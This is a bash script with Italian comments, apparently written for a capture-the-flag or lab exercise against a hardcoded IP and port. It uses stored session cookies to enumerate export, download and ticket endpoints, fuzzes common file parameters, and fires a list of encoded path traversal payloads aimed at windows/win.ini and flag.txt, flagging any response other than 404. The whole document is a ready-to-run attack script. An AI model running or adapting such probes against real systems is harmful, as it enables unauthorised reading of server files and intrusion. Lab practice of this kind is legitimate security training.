#!/bin/bash
# Cerca endpoint di export/download e testa path traversal (target Windows).
# Richiede cookies.txt. Uso: ./18_export_probe.sh
B="${B:-http://154.57.164.78:39263}"
C="cookies.txt"
[[ -f "$C" ]] || { echo "[-] cookies.txt mancante, esegui ./15_auth_recon.sh"; exit 1; }

g(){ curl -s -o /dev/null -w "%{http_code} %{size_download}b" -b "$C" "$1"; }

echo "### [A] openapi.json adesso (dopo i ticket) ###"
curl -s -b "$C" "$B/css/.well-known/qa/07b2141270/openapi.json"; echo; echo

echo "### [B] endpoint ticket / export / download ###"
for p in /tickets /tickets/ /tickets/1 /tickets/1/export /tickets/1.json /tickets/1.pdf \
         /export /export/1 /download /api/tickets /api/export /api/download \
         /case/1 /cases /report /report/1 /invoice/1 /bill; do
  printf "%-22s " "$p"; g "$B$p"; echo
done

echo
echo "### [C] parametri comuni di download/export (status/size) ###"
for ep in /export /download /tickets/1/export /report; do
  for par in file filename name path doc id template report format; do
    url="$B$ep?$par=openapi.json"
    printf "%-45s " "$ep?$par=..."; g "$url"; echo
  done
done

echo
echo "### [D] path traversal Windows su endpoint candidati ###"
TRAV=(
 "..%2f..%2f..%2f..%2fwindows%2fwin.ini"
 "....//....//....//windows//win.ini"
 "..%5c..%5c..%5c..%5cwindows%5cwin.ini"
 "C:%5cwindows%5cwin.ini"
 "..%2f..%2f..%2fflag.txt"
 "..%2f..%2f..%2fapp%2fflag.txt"
)
for ep in /export /download /tickets/1/export; do
  for par in file filename name path; do
    for t in "${TRAV[@]}"; do
      url="$B$ep?$par=$t"
      code=$(curl -s -o /dev/null -w "%{http_code}" -b "$C" "$url")
      [[ "$code" != "404" ]] && echo "HIT $code  $ep?$par=$t"
    done
  done
done
echo "[i] 'HIT' = risposta != 404 su un traversal: da investigare col curl diretto."
